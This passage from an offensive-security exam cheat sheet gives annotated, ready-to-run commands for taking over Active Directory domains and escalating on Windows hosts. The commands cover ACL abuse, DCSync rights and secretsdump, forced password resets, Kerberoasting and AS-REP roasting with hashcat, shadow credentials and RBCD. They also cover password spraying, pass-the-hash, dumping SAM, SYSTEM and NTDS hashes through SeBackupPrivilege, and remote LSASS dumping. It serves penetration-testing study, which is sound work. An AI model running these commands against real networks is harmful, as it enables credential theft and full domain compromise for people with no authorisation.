bloodhound-python -u '$USER' -p '$PASS' -d $DOMAIN -ns $IP -c all --zip

# 3. Load the zip into BloodHound, mark the user as Owned and look for:
#> Mark your user as Owned and look at "outbound control" (WriteOwner/GenericAll): that's where the ACL chain starts
#    Shortest Paths to Domain Admins / Outbound Object Control (WriteOwner, GenericAll)
```

### 11.3 ACL Abuse with bloodyAD (WriteOwner → Owner → GenericAll → ForceChangePassword)
Full ACL chain when you hold WriteOwner/WriteDacl over a principal (exam method):
```bash
# 1. Become owner of the target object (requires WriteOwner)
#> First link of the exam's ACL chain: with WriteOwner you become the owner of the target
#- bloodyAD : tool to query/modify AD objects over LDAP
#- --host $IP -d $DOMAIN -u -p : DC, domain and credentials
#- set owner <TARGET> '$USER' : sets your user as the target's owner
bloodyAD --host $IP -d $DOMAIN -u '$USER' -p '$PASS' set owner <TARGET> '$USER'

# 2. Grant yourself GenericAll / FullControl on the target (now requires being owner)
#> As owner, grant yourself GenericAll: now you can fully modify it (password, SPN, keys)
#- add genericAll <TARGET> '$USER' : adds a GenericAll (full control) ACE in your favor
bloodyAD --host $IP -d $DOMAIN -u '$USER' -p '$PASS' add genericAll <TARGET> '$USER'

# 3. ForceChangePassword, reset the target's password without knowing it
#> Reset the target's password without knowing it and take over its identity (if min password age doesn't block it)
#- set password <TARGET> 'NewP@ss123!' : sets a new password on the target
bloodyAD --host $IP -d $DOMAIN -u '$USER' -p '$PASS' set password <TARGET> 'NewP@ss123!'

# 4. If it fails with 'minimum password age' -> use Targeted Kerberoast instead (11.4)
#    or Shadow Credentials (11.6): these don't require a password reset

# 5. Other useful bloodyAD abuses
#> Other direct abuses: adding yourself to a privileged group or granting yourself DCSync rights
#- add groupMember <GROUP> '$USER' : adds you as a member of the given group
#- add dcsync '$USER' : grants your user the replication (DCSync) rights
bloodyAD --host $IP -d $DOMAIN -u '$USER' -p '$PASS' add groupMember <GROUP> '$USER'
bloodyAD --host $IP -d $DOMAIN -u '$USER' -p '$PASS' add dcsync '$USER'
```

### 11.4 Targeted Kerberoasting (GenericWrite/GenericAll on a user)
If you can write to a user but a password reset is blocked: assign an SPN, roast, remove it (exam method):
```bash
# 1. Sync the clock with the DC (Kerberos is sensitive to skew)
#> Kerberos rejects tickets with too much clock skew: sync with the DC before roasting
sudo timedatectl set-ntp off; sudo rdate -n $IP   # or: sudo ntpdate $IP

# 2. targetedKerberoast, sets a temporary SPN, extracts the TGS-REP hash, cleans up
#> When a password reset is blocked (min password age): assign an SPN to the target, extract its hash and clean up
#- targetedKerberoast.py : sets a temporary SPN, roasts, then removes the SPN
#- -v : verbose (shows what it's doing)
#- -d/-u/-p : domain and credentials (with GenericWrite on the target)
#- --dc-ip $IP : IP of the Domain Controller
python3 targetedKerberoast.py -v -d $DOMAIN -u '$USER' -p '$PASS' --dc-ip $IP

# 3. Crack the Kerberos 5 TGS-REP hash (etype 23) with hashcat
#> Crack the hash offline (mode 13100) with rockyou: if the password is weak you get the target's credentials
hashcat -m 13100 hash.txt /usr/share/wordlists/rockyou.txt

# 4. Verify the newly obtained credentials
#> Confirm the cracked credentials are valid before using them to log in
netexec smb $IP -u '<USER2>' -p '<PASS2>'
```

### 11.5 AS-REP Roasting & Classic Kerberoasting
Extracting Kerberos hashes across the whole domain:
```bash
# 1. AS-REP Roasting, users with 'Do not require preauth' (no credentials needed)
#> Users without Kerberos pre-auth hand you a crackable hash with NO credential at all: always try it with a user list
#- impacket-GetNPUsers $DOMAIN/ : looks for accounts without Kerberos pre-auth
#- -usersfile users.txt : user list to test
#- -dc-ip $IP -no-pass -format hashcat : DC, no password, hashcat format
#- netexec ldap ... --asreproast asrep.txt : same via NetExec, saves hashes to the file
impacket-GetNPUsers $DOMAIN/ -usersfile users.txt -dc-ip $IP -no-pass -format hashcat
netexec ldap $IP -u '$USER' -p '$PASS' --asreproast asrep.txt

# 2. Crack AS-REP (etype 23)
#> Crack the AS-REP hash offline (mode 18200) with rockyou
hashcat -m 18200 asrep.txt /usr/share/wordlists/rockyou.txt

# 3. Kerberoasting, every account with an SPN (requires a domain user)
#> With any domain user, request the hashes of every service account (SPN)
#- impacket-GetUserSPNs ... -request : requests the TGS tickets of accounts with an SPN
#- -outputfile kerb.txt : saves the hashes to the file
#- netexec ldap ... --kerberoasting kerb.txt : same via NetExec
impacket-GetUserSPNs $DOMAIN/'$USER':'$PASS' -dc-ip $IP -request -outputfile kerb.txt
netexec ldap $IP -u '$USER' -p '$PASS' --kerberoasting kerb.txt

# 4. Crack TGS-REP (etype 23)
#> Crack the TGS-REP hashes (mode 13100): service accounts often use weak passwords
hashcat -m 13100 kerb.txt /usr/share/wordlists/rockyou.txt
```

### 11.6 Shadow Credentials (alternative to ForceChangePassword)
If you have GenericWrite/GenericAll on a target and a password reset is blocked, write msDS-KeyCredentialLink:
```bash
# 1. Certipy shadow, adds a key credential and authenticates via PKINIT
#> Clean alternative to a password reset: write a key credential on the target and authenticate via PKINIT without changing its password
certipy shadow auto -u '$USER'@$DOMAIN -p '$PASS' -account <TARGET> -dc-ip $IP

# 2. pywhisker, manual alternative (generates a .pfx)
#> Same technique done manually: adds the key and generates a .pfx to authenticate with
#- pywhisker : manages Shadow Credentials (msDS-KeyCredentialLink)
#- -d/-u/-p : domain and credentials (with rights on the target)
#- --target <TARGET> : the victim account to write the key credential onto
#- --action add : adds the key and generates the .pfx
pywhisker -d $DOMAIN -u '$USER' -p '$PASS' --target <TARGET> --action add

# 3. Get a TGT/NT hash from the certificate
#> From the certificate, get the target's TGT and NTLM hash, to use to access its services
certipy auth -pfx <TARGET>.pfx -dc-ip $IP
```

### 11.7 Password Spraying & Credential Validation
Testing a password across many accounts or validating found credentials:
```bash
# 1. SMB spraying (one password, user list), stop at the first useful success
#> A common password tried against every user: finds reuse without tripping brute-force lockouts
netexec smb $IP -u users.txt -p 'Password123!' --continue-on-success

# 2. kerbrute passwordspray (quiet, via Kerberos)
#> Spraying via Kerberos: quieter than the SMB one and doesn't lock accounts out
#- kerbrute passwordspray : tries one password against many users via Kerberos
#- -d $DOMAIN --dc $IP : domain and Domain Controller
#- users.txt 'Password123!' : user list and the single password to try
kerbrute passwordspray -d $DOMAIN --dc $IP users.txt 'Password123!'

# 3. Verify credentials across multiple protocols (winrm = evil-winrm access)
#> Check WHERE the found credentials work: a [+] on winrm means a direct evil-winrm shell
netexec winrm $IP -u '$USER' -p '$PASS'
netexec ldap $IP -u '$USER' -p '$PASS'

# 4. Shell access with credentials or a hash (Pass-the-Hash)
#> Open the shell with a password, or, in Pass-the-Hash, directly with the NTLM hash with no cracking
evil-winrm -i $IP -u '$USER' -p '$PASS'
evil-winrm -i $IP -u Administrator -H '<NTLM_HASH>'
```

### 11.8 BloodHound Edge Map: Edge → Abuse Command (dacledit, owneredit, net rpc, RBCD)
For every relationship BloodHound highlights (the "Linux Abuse" tab), the ready-to-run command from Kali. Kerberos variant: after `export KRB5CCNAME=ticket.ccache`, add `-k -no-pass` instead of the password.
```bash
# 1. WriteOwner → become the object's owner (owneredit)
#> First step when BloodHound shows WriteOwner: by taking ownership you can then edit its DACL
#- owneredit.py : changes the owner of an AD object
#- -action write : writes (applies) the change
#- -new-owner '$USER' : the new owner (you)
#- -target '<TARGET>' : the object to take ownership of
#- '$DOMAIN'/'$USER':'$PASS' -dc-ip $IP : credentials and Domain Controller
owneredit.py -action write -new-owner '$USER' -target '<TARGET>' '$DOMAIN'/'$USER':'$PASS' -dc-ip $IP

# 2. WriteDacl / Owner → grant yourself FullControl on the object (dacledit)
#> With WriteDacl (or once you're owner) write yourself a FullControl ACE: you get full control of the target
#- dacledit.py : reads/modifies an object's DACL (its ACEs)
#- -action write -rights FullControl : adds a full-control ACE
#- -principal '$USER' : who to grant the right to (you)
#- -target '<TARGET>' : the object to write the ACE on
dacledit.py -action write -rights FullControl -principal '$USER' -target '<TARGET>' '$DOMAIN'/'$USER':'$PASS' -dc-ip $IP

# 3. FullControl on an OU with inheritance, Kerberos variant (-k -no-pass)
#> GenericAll on an OU: with -inheritance the right cascades down to every child object (users/computers inside)
#- -inheritance : makes the ACE inheritable by the OU's child objects
#- -target-dn '<OU_DN>' : the OU given by its Distinguished Name
#- -k -no-pass : uses the Kerberos ticket in KRB5CCNAME instead of a password
dacledit.py -action write -rights FullControl -inheritance -principal '$USER' -target-dn '<OU_DN>' '$DOMAIN'/'$USER' -k -no-pass -dc-ip $IP

# 4. WriteDacl on the domain → grant yourself DCSync rights, then dump
#> If you control the domain object's DACL, add replication rights and DCSync: game over
#- -rights DCSync : adds the replication ACEs (Get-Changes / Get-Changes-All)
#- -target-dn '<DOMAIN_DN>' : the domain object (e.g. DC=target,DC=htb)
#- impacket-secretsdump ... -just-dc : right after, runs the DCSync
dacledit.py -action write -rights DCSync -principal '$USER' -target-dn '<DOMAIN_DN>' '$DOMAIN'/'$USER':'$PASS' -dc-ip $IP
impacket-secretsdump '$DOMAIN'/'$USER':'$PASS'@$IP -just-dc

# 5. ForceChangePassword → reset the target's password (net rpc / rpcclient)
#> ForceChangePassword edge: change the target's password without knowing it and use its account
#- net rpc password '<TARGET>' 'NewP@ss123!' : sets the target's new password
#- -U "$DOMAIN"/"$USER"%"$PASS" : your credentials (domain/user%pass format)
#- -S $IP : server (Domain Controller) to connect to
#- rpcclient ... setuserinfo2 <TARGET> 23 '...' : rpcclient equivalent (level 23 = password)
net rpc password '<TARGET>' 'NewP@ss123!' -U "$DOMAIN"/"$USER"%"$PASS" -S $IP
rpcclient -U '$DOMAIN/$USER%$PASS' $IP -c "setuserinfo2 <TARGET> 23 'NewP@ss123!'"

# 6. GenericAll/AddMember on a GROUP → add yourself to the group (net rpc / bloodyAD)
#> GenericAll/AddMembers on a privileged group: join it and inherit its rights
#- net rpc group addmem '<GROUP>' '$USER' : adds the user to the group via RPC
#- -U .../-S $IP : credentials and server
#- bloodyAD ... add groupMember : same action via bloodyAD (LDAP)
net rpc group addmem '<GROUP>' '$USER' -U "$DOMAIN"/"$USER"%"$PASS" -S $IP
bloodyAD --host $IP -d $DOMAIN -u '$USER' -p '$PASS' add groupMember '<GROUP>' '$USER'

# 7. AddKeyCredentialLink (GenericWrite) → Shadow Credentials → PKINIT
#> GenericWrite on a user/computer: write msDS-KeyCredentialLink and authenticate via certificate without touching the password
certipy shadow auto -u '$USER'@$DOMAIN -p '$PASS' -account '<TARGET>' -dc-ip $IP

# 8. AllowedToAct (RBCD) → create a computer and configure the delegation
#> AddAllowedToAct edge: create your own computer, authorize it to impersonate on the target and get a ticket as Administrator
#- addcomputer.py -computer-name 'EVIL$' -computer-pass ... : creates a computer account you control
#- rbcd.py -delegate-to <TARGET$> -delegate-from EVIL$ -action write : configures the RBCD delegation on the target
#- getST.py -spn 'cifs/<target>' -impersonate Administrator : requests the ticket as Administrator via S4U
addcomputer.py -computer-name 'EVIL$' -computer-pass 'Pass123!' -dc-ip $IP '$DOMAIN/$USER:$PASS'
rbcd.py -delegate-to '<TARGET_COMPUTER$>' -delegate-from 'EVIL$' -action write '$DOMAIN/$USER:$PASS' -dc-ip $IP
getST.py -spn 'cifs/<target.fqdn>' -impersonate Administrator -dc-ip $IP '$DOMAIN/EVIL$:Pass123!'

# 9. PowerView equivalents (from a shell on a domain-joined host)
#> Same abuses but from a Windows shell with PowerView: useful when you have no direct connectivity to the DC from Kali
powershell -c "Set-DomainObjectOwner -Identity <TARGET> -OwnerIdentity '$USER'"
powershell -c "Add-DomainObjectAcl -TargetIdentity <TARGET> -PrincipalIdentity '$USER' -Rights All"
powershell -c "Add-DomainGroupMember -Identity '<GROUP>' -Members '$USER'"
```

---

## 12. Extended Privilege Escalation, SeBackup/SeRestore & Credential Hunting

Windows local escalation vectors beyond section 7: abusing backup privileges (key on the exam) and advanced credential hunting.

### 12.1 SeBackupPrivilege / SeRestorePrivilege, Dumping SAM/SYSTEM/NTDS
With SeBackupPrivilege you can read any file and dump the hashes (exam method):
```powershell
# 1. Confirm available privileges
#> Look for SeBackupPrivilege/SeRestorePrivilege: they let you read ANY file → a direct path to dumping hashes (exam method)
whoami /priv

# 2. Export the SAM and SYSTEM hives from the registry (from a shell on the target)
#> With SeBackup you can read the protected hives and export them: SAM+SYSTEM contain local accounts' NTLM hashes
#- reg save : exports a registry branch to a file
#- hklm\sam / hklm\system : the SAM (local hashes) and SYSTEM (boot key) hives
#- C:\Temp\sam / ...\system : destination files
reg save hklm\sam C:\Temp\sam
reg save hklm\system C:\Temp\system

# 3. Download them to the attacker machine (from Evil-WinRM: download sam / download system)
#> Bring the hives to your Kali box to extract the hashes offline (Evil-WinRM's download command)
download C:\Temp\sam
download C:\Temp\system
```
```bash
# 4. Extract the local NTLM hashes with pypykatz (or impacket-secretsdump)
#> Rebuild the local NTLM hashes offline from the hives, including the local Administrator's
#- pypykatz registry --sam sam system : extracts the hashes from the SAM+SYSTEM hives
#- impacket-secretsdump -sam sam -system system LOCAL : Impacket equivalent (offline LOCAL mode)
pypykatz registry --sam sam system
impacket-secretsdump -sam sam -system system LOCAL

# 5. Pass-the-Hash as Administrator with the obtained hash
#> Use the Administrator's hash in Pass-the-Hash to log in: root with nothing to crack (closing out the exam)
evil-winrm -i $IP -u Administrator -H '<ADMIN_NTLM_HASH>'
```
```powershell
# 6. On a Domain Controller: dump NTDS.dit via diskshadow + robocopy
#> On a DC, NTDS.dit is in use: copy it from a VSS shadow copy with robocopy /b, which leverages SeBackup to bypass the ACL
#- diskshadow /s script.txt : runs a diskshadow script that creates a shadow copy (e.g. mounts X:)
#- robocopy /b X:\Windows\NTDS . ntds.dit : /b = backup mode (uses SeBackup, ignores ACLs)
#- reg save hklm\system ... : saves the SYSTEM hive with the boot key
diskshadow /s script.txt      # creates a VSS snapshot of the C: drive
robocopy /b X:\Windows\NTDS . ntds.dit
reg save hklm\system C:\Temp\system
```
```bash
# 7. Extract every domain hash from NTDS.dit
#> From NTDS.dit + SYSTEM, extract every hash of the WHOLE domain offline: total compromise from a backup privilege
#- -ntds ntds.dit : AD database copied from the DC
#- -system system : SYSTEM hive with the decryption key
#- LOCAL : offline file parsing (no connection)
impacket-secretsdump -ntds ntds.dit -system system LOCAL
```

### 12.2 Advanced Credential Hunting (Registry, DPAPI, Autologon, WiFi)
Systematic search for credentials saved on the system:
```powershell
# 1. Cleartext autologon in the registry
#> The autologon password is saved in cleartext in the registry: a quick check that often pays off
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" | findstr /i "DefaultUserName DefaultPassword"

# 2. Saved credentials and cmdkey
#> Credentials stored by the system (cmdkey) and saved PuTTY/WinSCP sessions: often reusable on other hosts
cmdkey /list
reg query HKCU\Software\SimonTatham\PuTTY\Sessions   # PuTTY/WinSCP sessions

# 3. Recursive search for sensitive strings in files
#> Search for "password" in files and sensitive formats (KeePass .kdbx, web.config): credentials left lying around
#- findstr /s : recursive search through subfolders
#- /i : case-insensitive
#- "password pass pwd" : strings to search (space = OR)
#- Get-ChildItem -Include ... -Recurse : finds sensitive files (KeePass, web.config, unattend.xml)
findstr /si "password pass pwd" C:\*.xml C:\*.ini C:\*.txt C:\*.config 2>nul
Get-ChildItem -Path C:\ -Include *.kdbx,*.config,unattend.xml,web.config -Recurse -EA SilentlyContinue

# 4. Saved WiFi passwords
#> Saved WiFi network passwords can be recovered in cleartext: sometimes they match domain passwords
#- netsh wlan show profile : lists the saved WiFi profiles
#- name="<SSID>" key=clear : shows the cleartext password of the given profile
netsh wlan show profile
netsh wlan show profile name="<SSID>" key=clear
```
```bash
# 5. DPAPI, decrypt saved blobs/credentials (remotely with netexec)
#> DPAPI protects browser passwords, WiFi and saved credentials: the module extracts and decrypts them remotely
netexec smb $IP -u '$USER' -p '$PASS' -M dpapi
# 6. Remote LSASS dump for in-memory hashes
#> Dumps LSASS remotely and extracts hashes/passwords of logged-in users, without touching the target's disk
netexec smb $IP -u '$USER' -p '$PASS' -M lsassy
```

---

## 🔗 Key External Resources

- 🪟 **Living-off-the-Land Binaries & Scripts**: [LOLBAS Project](https://lolbas-project.github.io/)
- 🏰 **In-Depth Active Directory Methodology**: [HackTricks Active Directory](https://book.hacktricks.xyz/windows-hardening/active-directory-methodology)
- 💉 **Windows Payloads & Injection**: [PayloadsAllTheThings Windows](https://github.com/swisskyrepo/PayloadsAllTheThings)
- 🐍 **Official Impacket Suite**: [Fortra Impacket GitHub](https://github.com/fortra/impacket)
- 📜 **Active Directory Certificate Services**: [Certipy GitHub](https://github.com/ly4k/Certipy)
- 🐚 **Reverse Shell Generator**: [RevShells](https://www.revshells.com/)
